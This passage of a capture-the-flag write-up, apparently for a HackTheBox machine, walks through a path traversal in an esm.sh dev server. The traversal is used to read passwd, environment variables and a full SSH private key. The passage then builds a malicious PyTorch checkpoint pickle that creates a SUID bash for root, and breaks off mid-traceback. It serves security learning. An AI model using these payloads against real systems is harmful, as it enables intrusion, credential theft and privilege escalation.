I’ll also check out the `uploads` directory. The full website isn’t in this container, but the `uploads` folder is:

```kotlin
datawrangler@data-wrangler:/var/www/research.bedside.htb$ ls
uploads
datawrangler@data-wrangler:/var/www/research.bedside.htb$ ls uploads/
0xdf.png  malicious.pdf  malicious.pickle.gz  ping.pdf  ping.pickle.gz  test.pdf
```

Both `uploads` and `datastore` are mounted in from the host:

```bash
datawrangler@data-wrangler:/var/www/research.bedside.htb$ cat /proc/mounts | grep -i -e uploads -e datastore
/dev/sda4 /datastore ext4 rw,relatime,errors=remount-ro 0 0
/dev/sda4 /var/www/research.bedside.htb/uploads ext4 rw,relatime,errors=remount-ro 0 0
```

#### Listening Services

Without access to `ss` or `netstat`, I can use `/proc/net/tcp` to get that same data:

```ruby
datawrangler@data-wrangler:/$ cat /proc/net/tcp
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode                                                     
   0: 0100007F:91D3 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12204 1 00000000bef32f60 100 0 0 10 0                     
   1: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12154 1 0000000092b70601 100 0 0 10 0                     
   2: 00000000:0050 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12532 1 000000008b2a9a82 100 0 0 10 0                     
   3: BFF8810A:BB4A A90F0A0A:01BB 01 00000000:00000000 00:00000000 00000000   988        0 465390 1 0000000066b7ab6e 22 0 0 10 -1                    
   4: BFF8810A:D8B8 A90F0A0A:01BB 01 00000000:00000000 00:00000000 00000000   988        0 464635 1 00000000baf58116 22 0 0 10 -1                    
   5: BFF8810A:0016 A90F0A0A:E1DE 01 00000000:00000000 02:00061B92 00000000     0        0 460727 2 000000005e511242 22 4 1 10 -1                    
   6: BFF8810A:E88C A90F0A0A:01BB 01 0000000B:00000000 01:00000016 00000000   988        0 464564 3 000000006c3b2de1 22 4 27 10 -1  
```

Each line is a socket, with the local address and port in hex, and the state in the `st` column, where `0A` is listening. With a little `bash` foo, I can print listening ports on IPv4 and IPv6:

```bash
datawrangler@data-wrangler:/$ cat /proc/net/tcp /proc/net/tcp6 | while read -r _ laddr _ st _; do [ "$st" = 0A ] && printf '%x:%d\n' "0x${laddr%%:*}" "0x${laddr##*:}"; done | sort -u
0:22
0:3000
0:80
100007f:37331
```

I could do some more fancy stuff to get the IPs from a hex number to the standard notation, but this is enough to see most are on any interface, and 37331 is on localhost. I won’t end up needing 37331.

#### HTTP - TCP 3000

Port 3000 is the one that `nmap` showed as filtered from the outside. I can guess that it’s likely an HTTP server, and use `curl` to query it:

```html
datawrangler@data-wrangler:/$ curl localhost:3000
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Bedside Clinic - Image Viewer</title>
  <style>
    body {
      font-family: 'Segoe UI', sans-serif;
      background-color: #f4f9fc;
      color: #0b3d91;
      margin: 0;
      padding: 20px;
    }

    h1 {
      text-align: center;
      color: #0b3d91;
    }

    #root {
      display: flex;
      flex-direction: column;
      align-items: center;
    }

    .viewer {
      display: flex;
      flex-direction: column;
      align-items: center;
      margin-top: 20px;
    }

    .mask-grid {
      display: grid;
      grid-template-columns: repeat(5, 40px);
      gap: 2px;
      margin-top: 10px;
    }

    .cell {
      width: 40px;
      height: 40px;
      display: flex;
      justify-content: center;
      align-items: center;
      font-weight: bold;
      border-radius: 4px;
      color: #ffffff;
    }

    .cell-0 { background-color: #a0c4ff; }
    .cell-1 { background-color: #0077b6; }

    .controls {
      margin-top: 15px;
      display: flex;
      gap: 10px;
      align-items: center;
    }

    .controls button {
      padding: 6px 12px;
      font-size: 14px;
      border-radius: 4px;
      border: none;
      background-color: #0b3d91;
      color: white;
      cursor: pointer;
    }

    .controls button:disabled {
      background-color: #a0c4ff;
      cursor: not-allowed;
    }
  </style>
</head>
<body>
  <h1>Bedside Clinic - Image Viewer</h1>
  <div id="root"></div>

  <script type="module">
        import React from './vendor/react.js';
        import ReactDOM from './vendor/react-dom.js';
        import _ from './vendor/lodash.js';

    // Simulate fetching multi-slice MRI + mask data
    async function fetchSlices() {
      // For demo: generate 5 slices with random masks
      const slices = [];
      for (let i = 0; i < 5; i++) {
        const mask = Array.from({ length: 5 }, () =>
          Array.from({ length: 5 }, () => Math.round(Math.random()))
        );
        slices.push({ id: `slice_${i+1}`, mask });
      }
      return slices;
    }

    function MaskGrid({ mask }) {
      return (
        <div className="mask-grid">
          {mask.flat().map((cell, idx) => (
            <div key={idx} className={`cell cell-${cell}`}>{cell}</div>
          ))}
        </div>
      );
    }

    function Viewer({ slices }) {
      const [currentIndex, setCurrentIndex] = React.useState(0);
      const slice = slices[currentIndex];

      const prevSlice = () => setCurrentIndex(idx => Math.max(0, idx - 1));
      const nextSlice = () => setCurrentIndex(idx => Math.min(slices.length - 1, idx + 1));

      return (
        <div className="viewer">
          <h2>{slice.id}</h2>
          <MaskGrid mask={slice.mask} />
          <div className="controls">
            <button onClick={prevSlice} disabled={currentIndex === 0}>Previous Slice</button>
            <span>Slice {currentIndex + 1} / {slices.length}</span>
            <button onClick={nextSlice} disabled={currentIndex === slices.length - 1}>Next Slice</button>
          </div>
        </div>
      );
    }

    function App() {
      const [slices, setSlices] = React.useState([]);

      React.useEffect(() => {
        fetchSlices().then(setSlices);
      }, []);

      return slices.length > 0 ? <Viewer slices={slices} /> : <p>Loading slices...</p>;
    }

    ReactDOM.render(<App />, document.getElementById('root'));
  </script>
</body>
</html>
<script type="module">import createHotContext from"/@hmr";const hot=createHotContext("/index.html");hot.watch(()=>location.reload());</script><script>console.log("%c💚 Built with esm.sh/x, please uncheck \"Disable cache\" in Network tab for better DX!", "color:green")</script>
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

I could upload Chisel and create a tunnel to interact with the page, but this is actually enough information to go on. The interesting parts of the page are:

-   It pulls three libraries from a local `vendor` directory: `./vendor/react.js`, `./vendor/react-dom.js`, and `./vendor/lodash.js`.
-   The trailing scripts show the page is “Built with esm.sh/x” and wire up hot-module reloading through an import from `/@hmr`.

[esm.sh](https://github.com/esm-dev/esm.sh) describes itself as “a no-build JavaScript CDN for modern web development”. It lets a page use JSX directly in HTML without any build steps. The source is sent to the server, compiled, and served back to the browser as a JavaScript module. That’s how this page can have raw JSX in a `script` tag.

### File Read / Directory Traversal

#### POC

The import from `/@hmr`, the `hot.watch(()=>location.reload())` call, and the “Built with esm.sh/x” message all point to the esm.sh dev server running with hot module reloading, serving a project directory on port 3000.

Searching for vulnerabilities returns a bunch of CVEs:

![Search results for esm.sh cve, with several path traversal and file inclusion advisories including CVE-2025-59341, CVE-2026-44593, and CVE-2026-44594](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6f92a17e29b95bc8.png)

![Search results for esm.sh cve, with several path traversal and file inclusion advisories including CVE-2025-59341, CVE-2026-44593, and CVE-2026-44594](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-6f92a17e29b9.webp)

Many of these are path traversal vulnerabilities. [This 2026 advisory](https://github.com/advisories/GHSA-g3c2-rjq2-c763) details CVE-2026-102657, which says I can do basic path traversal if I URL-encode the dots. Go’s `ServeMux` cleans up a plain `/../` in the path with a redirect, but lets `%2e%2e` through to the file handler. I’ll use `--path-as-is` so that `curl` doesn’t resolve the dot segments itself before sending the request. It works:

```ruby
datawrangler@data-wrangler:/$ curl --path-as-is 'http://127.0.0.1:3000/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:991:991:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:990:990:System Message Bus:/nonexistent:/usr/sbin/nologin
sshd:x:989:65534:sshd user:/run/sshd:/usr/sbin/nologin
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
_laurel:x:987:987::/var/log/laurel:/bin/false
polkitd:x:986:986:User for polkitd:/:/usr/sbin/nologin
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

#### Enumeration

The first thing I’m interested in is what user the web server is running as, so I’ll dump the environment variables:

```swift
datawrangler@data-wrangler:/$ curl --path-as-is -s 'http://127.0.0.1:3000/%2e%2e/%2e%2e/%2e%2e/%2e%2e/proc/self/environ' -o- | tr '\0' '\n'
LANG=en_GB.UTF-8
LANGUAGE=en_GB:en
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin
USER=developer
LOGNAME=developer
HOME=/home/developer
SHELL=/bin/bash
INVOCATION_ID=bdae73e4cd1c4077b93b25e7584edcc5
JOURNAL_STREAM=9:12073
SYSTEMD_EXEC_PID=1429
MEMORY_PRESSURE_WATCH=/sys/fs/cgroup/system.slice/esm.service/memory.pressure
MEMORY_PRESSURE_WRITE=c29tZSAyMDAwMDAgMjAwMDAwMAA=
```

It’s the developer user.

The hostname is `bedside`, not `data-wrangler`, so this service is running on the host and not in the container:

```
datawrangler@data-wrangler:/$ curl --path-as-is -s 'http://127.0.0.1:3000/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/hostname'
bedside
```

I can read the `user.txt` flag:

```swift
datawrangler@data-wrangler:/$ curl --path-as-is -s 'http://127.0.0.1:3000/%2e%2e/%2e%2e/%2e%2e/%2e%2e/home/developer/user.txt' 
177b8ac3************************
```

I can also read developer’s SSH key:

```swift
datawrangler@data-wrangler:/$ curl --path-as-is -s 'http://127.0.0.1:3000/%2e%2e/%2e%2e/%2e%2e/%2e%2e/home/developer/.ssh/id_rsa' 
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
```

Despite the name, this key is not RSA. It’s an ed25519 key, which would typically be named `id_ed25519`.

### SSH

I’ll save that key to a file on my host, and use it to log into the host machine as the developer user:

```sql
oxdf@hacky$ ssh -i ~/keys/bedside-developer developer@bedside.htb
================================================================================
|                                                                              |
|                         BEDSIDE CLINIC NETWORK                               | 
|                                                                              |
|          Authorized Access Only. All activities are monitored.               |
|                                                                              |
|  NOTICE TO SYSTEM ADMINISTRATORS:                                            |
|  - Maintain patient data confidentiality and HIPAA compliance.               |
|  - Always check the Change Management schedule before escalating.            |
|  - Follow IT security policies for updates, backups, and monitoring.         |
|                                                                              |
|  SYSTEM OPERATIONS TEAM                                                      |
|  Bedside Clinic - Clinical IT Department                                     |
|                                                                              |
================================================================================

Linux bedside 6.12.95+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.95-1 (2026-07-04) x86_64
...[snip]...
developer@bedside:~$
```

## Shell as root

### Enumeration

#### Users

The developer user’s home directory has standard stuff, plus `user.txt`, and a `projects` directory:

```
developer@bedside:~$ ls -la
total 36
drwx------ 5 developer developer 4096 Jul 13 14:00 .
drwxr-xr-x 3 root      root      4096 Jul 13 14:00 ..
lrwxrwxrwx 1 root      root         9 Jul 13 12:02 .bash_history -> /dev/null
-rw-r--r-- 1 developer developer  220 Nov  9  2025 .bash_logout
-rw-r--r-- 1 developer developer 3526 Nov  9  2025 .bashrc
drwxrwxr-x 3 developer developer 4096 Jul 13 14:00 .local
-rw-r--r-- 1 developer developer  807 Nov  9  2025 .profile
drwxrwxr-x 3 developer developer 4096 Jul 13 14:00 projects
drwxrwxr-x 2 developer developer 4096 Jul 13 14:00 .ssh
-rw-r----- 1 root      developer   33 Nov 29 00:21 user.txt
```

`projects` has the webserver running on port 3000. Not much of interest here.

There are no other users with home directories in `/home`:

```
developer@bedside:/home$ ls
developer
```

Interestingly, the datawrangler user shows up in `passwd` on this machine, with a home directory in `/home`, despite the folder not being there:

```bash
developer@bedside:/$ cat /etc/passwd | grep 'sh$'
root:x:0:0:root:/root:/bin/bash
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
```

developer does have a `sudo` grant:

```ruby
developer@bedside:/$ sudo -l
Matching Defaults entries for developer on bedside:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

They can run the `bedside_trainer.py` script as any user without a password.

#### bedside_trainer.py

`/opt/trainer/bedside_trainer.py` is a script for training a medical-imaging model built on MONAI (Medical Open Network for AI, a PyTorch framework for healthcare imaging):

```python
#!/usr/bin/env python3
"""
Bedside Clinic - MONAI trainer (v0.1.0-beta)

This software is an internal beta release intended for use by company staff and developers
for testing, experimentation, and development purposes only.

Key points:

- Staff must **exercise caution** and ensure proper backups of any data used with this tool.
- This tool should **not be used for clinical decision-making** or in patient care.
- Further development, testing, and validation are required before any production deployment.

Usage:
    python bedside_trainer.py [--epochs N] [--batch-size N] [--lr LR] [--scanner /dev/usbscanner0]

Notes:
- Root access is required if specifying a hardware scanner.
- RAW_DIR is currently a placeholder for future integration. Preprocessing features will be added in the future to handle more complex files (DICOM, NIfTI, etc.)
- Current data flow is as follows: [staging/] > [processed/] > (DataLoader) > model
- Script is currently fully functional with image files (jpeg, png, etc.). Refer to allowed extensions for supported types.

"""

import os
import sys
import shutil
import argparse
from pathlib import Path
from datetime import datetime
import logging
import warnings
import torch
import torch.nn as nn
import torch.optim as optim
from torch.utils.tensorboard import SummaryWriter
from torch.utils.data import DataLoader

# MONAI imports
warnings.filterwarnings("ignore", category=FutureWarning)
from monai.data import Dataset, CacheDataset
from monai.transforms import (
    Compose, LoadImaged, EnsureChannelFirstd, ScaleIntensityd,
    RandSpatialCropd, ToTensord, EnsureTyped, ResizeWithPadOrCropd
)
from monai.handlers import CheckpointLoader  # <-- Correct import

# --------------------------                              
# Datastore paths
# --------------------------                              
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
LOGS_DIR = DATASTORE_ROOT / "logs"
MODELS_DIR = DATASTORE_ROOT / "models"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
RAW_DIR = DATASTORE_ROOT / "raw"
STAGING_DIR = DATASTORE_ROOT / "staging"

for d in (CHECKPOINT_DIR, LOGS_DIR, MODELS_DIR, PROCESSED_DIR, RAW_DIR, STAGING_DIR):
    d.mkdir(parents=True, exist_ok=True)

# --------------------------
# Logging setup
# --------------------------
log_file = LOGS_DIR / f"training_{datetime.now().strftime('%Y%m%d-%H%M%S')}.log"
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    handlers=[
        logging.FileHandler(log_file),
        logging.StreamHandler(sys.stdout)
    ]
)
logger = logging.getLogger(__name__)

# --------------------------
# File types
# --------------------------
ALLOWED_EXTS = {
    "jpeg", "jpg", "png", "bmp", "tiff", "tif",
    "gif", "dcm", "ima", "mhd", "raw", "nrrd",
    "nii", "gz", "hdr", "img", "zip", "tar", "tar.gz", "7z",
    "pdf", "txt", "npy"
}

# --------------------------
# Device
# --------------------------
DEVICE = torch.device("cuda" if torch.cuda.is_available() else "cpu")

# --------------------------
# Utility functions
# --------------------------
def find_latest_checkpoint(checkpoint_dir: Path):
    ckpts = sorted(checkpoint_dir.glob("*.pt"), key=os.path.getmtime)
    return ckpts[-1] if ckpts else None

def is_nifti(p: Path):
    return p.suffix in (".nii", ".gz") and (p.name.endswith(".nii") or p.name.endswith(".nii.gz"))

def collect_processed_files(processed_dir: Path, limit=None):
    files = [p for p in processed_dir.glob("**/*") if p.is_file() and p.suffix.lower().lstrip(".") in ALLOWED_EXTS]
    if limit:
        files = files[:limit]
    return [{"image": str(p)} for p in files]

def conservative_promote_from_staging(staging_dir: Path, processed_dir: Path, max_files=100):
    promoted = 0
    for p in sorted(staging_dir.iterdir()):
        if promoted >= max_files:
            break
        if not p.is_file():
            continue
        ext = p.suffix.lower().lstrip(".")
        if ext in ALLOWED_EXTS:
            dest = processed_dir / p.name
            try:
                shutil.move(str(p), str(dest))
                promoted += 1
            except Exception as e:
                logger.warning(f"Failed to promote {p}: {e}")
    return promoted

def prepare_dataloader_from_processed(processed_dir: Path, batch_size: int):
    data = collect_processed_files(processed_dir)
    if not data:
        return None, 0

    contains_nifti = any(is_nifti(Path(d["image"])) for d in data)

    if contains_nifti:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            RandSpatialCropd(keys=["image"], roi_size=(64,64,64), random_size=False),
            EnsureTyped(keys=["image"])
        ])
        dataset = CacheDataset(data=data, transform=transforms, cache_rate=1.0, num_workers=1)
    else:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            ResizeWithPadOrCropd(keys=["image"], spatial_size=(64,64)),
            ToTensord(keys=["image"]),
            EnsureTyped(keys=["image"])
        ])
        dataset = Dataset(data=data, transform=transforms)

    dataloader = DataLoader(dataset, batch_size=batch_size, shuffle=True, num_workers=1)
    return dataloader, len(data)

def build_model(dataloader=None, hidden_dim=128):
    if dataloader is None:
        raise ValueError("Dataloader must be provided to infer input size.")
    sample_batch = next(iter(dataloader))["image"].to(torch.device("cpu"))
    n_features = sample_batch.numel() // sample_batch.shape[0]
    logger.info(f"Auto-detected input features: {n_features}")
    model = nn.Sequential(
        nn.Flatten(),
        nn.Linear(n_features, hidden_dim),
        nn.ReLU(),
        nn.Linear(hidden_dim, 1)
    )
    return model

# --------------------------
# Main
# --------------------------
def main():
    parser = argparse.ArgumentParser(description="MONAI trainer with datastore integration")
    parser.add_argument("--epochs", "-e", type=int, default=50, help="Number of training epochs")
    parser.add_argument("--batch-size", "-b", type=int, default=4, help="Batch size")
    parser.add_argument("--lr", type=float, default=1e-3, help="Learning rate")
    parser.add_argument("--scanner", type=str, default=None, help="Hardware scanner device (requires root)")
    args = parser.parse_args()

    if args.scanner and os.geteuid() != 0:
        logger.error("Root access required to use a hardware scanner. Exiting.")
        sys.exit(1)

    NUM_EPOCHS = args.epochs
    BATCH_SIZE = args.batch_size
    LEARNING_RATE = args.lr
    SAVE_INTERVAL = 5

    logger.info(f"Device: {DEVICE}")

    dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
    if n_data == 0:
        promoted = conservative_promote_from_staging(STAGING_DIR, PROCESSED_DIR, max_files=200)
        if promoted:
            logger.info(f"Promoted {promoted} files from staging -> processed")
            dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
        else:
            logger.warning("No data available to train. Exiting.")
            return

    logger.info(f"Using {n_data} samples for training.")

    model = build_model(dataloader).to(DEVICE)
    optimizer = optim.Adam(model.parameters(), lr=LEARNING_RATE)
    loss_fn = nn.MSELoss()

    # --------------------------
    # Checkpoint loading (MONAI-compatible callable form)
    # --------------------------
    latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )

        # Minimal mock engine for MONAI handler compatibility
        class MockEngine:
            def __init__(self):
                self.state = type("State", (), {})()
                self.state.max_epochs = None
                self.state.epoch = 0

        engine = MockEngine()
        loader(engine)  # invoke the handler directly

        # Retrieve saved epoch if available
        if hasattr(engine.state, "epoch") and engine.state.epoch:
            start_epoch = engine.state.epoch
        elif hasattr(loader, "loaded_objects") and "epoch" in loader.loaded_objects:
            start_epoch = loader.loaded_objects["epoch"]

        logger.info(f"Resuming from epoch {start_epoch}")

    writer = SummaryWriter(log_dir=str(LOGS_DIR / datetime.now().strftime("%Y%m%d-%H%M%S")))

    # Training loop
    for epoch in range(start_epoch, NUM_EPOCHS):
        model.train()
        epoch_loss = 0.0
        for batch in dataloader:
            imgs = batch["image"].to(DEVICE)
            target = torch.zeros((imgs.shape[0], 1), device=DEVICE)

            optimizer.zero_grad()
            out = model(imgs)
            loss = loss_fn(out, target)
            loss.backward()
            optimizer.step()
            epoch_loss += float(loss.item())

        avg_loss = epoch_loss / max(1, len(dataloader))
        logger.info(f"[EPOCH {epoch+1}/{NUM_EPOCHS}] avg_loss: {avg_loss:.6f}")

        if (epoch + 1) % SAVE_INTERVAL == 0 or (epoch + 1) == NUM_EPOCHS:
            ckpt_payload = {
                "epoch": epoch + 1,
                "model": model.state_dict(),
                "optimizer": optimizer.state_dict()
            }
            ckpt_name = CHECKPOINT_DIR / f"checkpoint_epoch_{epoch+1}.pt"
            torch.save(ckpt_payload, ckpt_name)
            logger.info(f"Saved checkpoint: {ckpt_name}")

    # Save final model
    final_model_file = MODELS_DIR / f"final_model_{datetime.now().strftime('%Y%m%d-%H%M%S')}.pt"
    torch.save({"model": model.state_dict()}, final_model_file)
    logger.info(f"Saved final model: {final_model_file}")
    logger.info("Training completed.")
    writer.close()


if __name__ == "__main__":
    main()
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

The script loads training data from `/datastore/processed`. If that’s empty, it first promotes files from `/datastore/staging` (which is where `pdf_watcher.py` in the container writes its output) into `processed`. Then it builds a model based on a sample of that data, loads the most recent checkpoint if there is one, trains, and saves new checkpoints and a final model.

### Script Exploit

#### Vulnerability

The vulnerable code is:

```python
    # --------------------------
    # Checkpoint loading (MONAI-compatible callable form)
    # --------------------------
    latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )
```

`CheckpointLoader` loads the file with `torch.load`, and a `.pt` file is a pickle. The MONAI advisory for [CVE-2025-58756](https://github.com/Project-MONAI/MONAI/security/advisories/GHSA-6vm5-6jv9-rjpj) has a POC that abuses `CheckpointLoader` in this way. If I can get a malicious file into `latest_ckpt`, I can abuse pickle deserialization just as I did on the foothold. I showed a similar attack with a malicious PyTorch model in [HTB: Blurry](https://0xdf.gitlab.io/2024/10/12/htb-blurry.html).

It comes from `find_latest_checkpoint(CHECKPOINT_DIR)`, which is defined as:

```python
def find_latest_checkpoint(checkpoint_dir: Path):
    ckpts = sorted(checkpoint_dir.glob("*.pt"), key=os.path.getmtime)
    return ckpts[-1] if ckpts else None
```

It’s listing all the `.pt` files in `CHECKPOINT_DIR`, which is defined at the top of the script:

```python
# --------------------------                              
# Datastore paths
# --------------------------                              
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
LOGS_DIR = DATASTORE_ROOT / "logs"
MODELS_DIR = DATASTORE_ROOT / "models"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
RAW_DIR = DATASTORE_ROOT / "raw"
STAGING_DIR = DATASTORE_ROOT / "staging"
```

As developer, I don’t have access to `/datastore`. It’s owned by datawrangler and the dataops group, with no permissions for anyone else. That explains the datawrangler account in `passwd` on the host. It has the same user and group IDs as the one in the container (988 and 1001), so the ownership lines up on both sides of the mount, and from the container datawrangler can access it:

```haskell
datawrangler@data-wrangler:/datastore$ ls -l
total 632
drwxrwx--- 2 datawrangler dataops   4096 Jul 13 13:00 checkpoints
drwxrwx--- 2 datawrangler dataops   4096 Jul 15 23:38 logs
drwxrwx--- 2 datawrangler dataops   4096 Jul 13 13:00 models
drwxrwx--- 2 datawrangler dataops   4096 Jul 13 13:00 processed
drwxrwx--- 2 datawrangler dataops   4096 Jul 13 13:00 raw
drwxrwx--- 2 datawrangler dataops 622592 Nov 30 23:16 staging
```

#### Payload

I’ll create a Python payload using PyTorch:

```python
# /// script
# requires-python = ">=3.13"
# dependencies = [
#     "numpy",
#     "torch",
# ]
# ///
import os
import torch

class Payload:
    def __reduce__(self):
        return (os.system, ("cp /bin/bash /var/tmp/0xdf; chmod 6777 /var/tmp/0xdf",))

payload = {"model": Payload()}

torch.save(payload, 'checkpoint.pt')
```

I’m using `/var/tmp` because both `/tmp` and `/dev/shm` are mounted `nosuid`:

```bash
developer@bedside:/opt/trainer$ mount | grep -e shm -e '/tmp'
tmpfs on /dev/shm type tmpfs (rw,nosuid,nodev,inode64)
tmpfs on /tmp type tmpfs (rw,nosuid,nodev,nr_inodes=1048576,inode64)
```

Running this creates `checkpoint.pt`:

```
oxdf@hacky$ uv run root-payload.py 
oxdf@hacky$ ls checkpoint.pt 
checkpoint.pt
```

#### Exploit

I’ll serve the directory with `checkpoint.pt` and fetch it into the `checkpoints` directory:

```ruby
datawrangler@data-wrangler:/datastore/checkpoints$ curl 10.10.15.169/checkpoint.pt -o checkpoint.pt
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  1343  100  1343    0     0  29303      0 --:--:-- --:--:-- --:--:-- 29844
datawrangler@data-wrangler:/datastore/checkpoints$ ls
checkpoint.pt
```

If I run the script now, it will crash:

```python
developer@bedside:~$ sudo python3 /opt/trainer/bedside_trainer.py
2026-12-01 02:33:11,737 | INFO | Device: cpu
2026-12-01 02:33:11,739 | INFO | Using 3 samples for training.
Traceback (most recent call last):
  File "/opt/trainer/bedside_trainer.py", line 276, in <module>
    main()
    ~~~~^^
  File "/opt/trainer/bedside_trainer.py", line 202, in main
    model = build_model(dataloader).to(DEVICE)
            ~~~~~~~~~~~^^^^^^^^^^^^
  File "/opt/trainer/bedside_trainer.py", line 157, in build_model
    sample_batch = next(iter(dataloader))["image"].to(torch.device("cpu"))
                   ~~~~^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/torch/utils/data/dataloader.py", line 701, in __next__
    data = self._next_data()
  File "/usr/local/lib/python3.13/dist-packages/torch/utils/data/dataloader.py", line 1465, in _next_data
    return self._process_data(data)
           ~~~~~~~~~~~~~~~~~~^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/torch/utils/data/dataloader.py", line 1491, in _process_data
    data.reraise()
    ~~~~~~~~~~~~^^
  File "/usr/local/lib/python3.13/dist-packages/torch/_utils.py", line 715, in reraise
    raise exception
RuntimeError: Caught RuntimeError in DataLoader worker process 0.
Original Traceback (most recent call last):
  File "/usr/local/lib/python3.13/dist-packages/monai/transforms/transform.py", line 150, in apply_transform
    return _apply_transform(transform, data, unpack_items, lazy, overrides, log_stats)
  File "/usr/local/lib/python3.13/dist-packages/monai/transforms/transform.py", line 98, in _apply_transform
    return transform(data, lazy=lazy) if isinstance(transform, LazyTrait) else transform(data)
                                                                               ~~~~~~~~~^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/transforms/io/dictionary.py", line 163, in __call__
    data = self._loader(d[key], reader)
  File "/usr/local/lib/python3.13/dist-packages/monai/transforms/io/array.py", line 282, in __call__
    raise RuntimeError(
    ...<4 lines>...
    )
RuntimeError: LoadImage cannot find a suitable reader for file: /datastore/processed/d170d425-e207-45af-aad5-02715e9ac46d.txt.
    Please install the reader libraries, see also the installation instructions:
    https://docs.monai.io/en/latest/installation.html#installing-the-recommended-dependencies.
   The current registered: [<monai.data.image_reader.NumpyReader object at 0x7ff3ddf2e3c0>, <monai.data.image_reader.PILReader object at 0x7ff3ddf2e510>].


The above exception was the direct cause of the following exception:

Traceback (most recent call last):
  File "/usr/local/lib/python3.13/dist-packages/torch/utils/data/_utils/worker.py", line 351, in _worker_loop
    data = fetcher.fetch(index)  # type: ignore[possibly-undefined]
  File "/usr/local/lib/python3.13/dist-packages/torch/utils/data/_utils/fetch.py", line 52, in fetch
    data = [self.dataset[idx] for idx in possibly_batched_index]
            ~~~~~~~~~~~~^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/data/dataset.py", line 108, in __getitem__
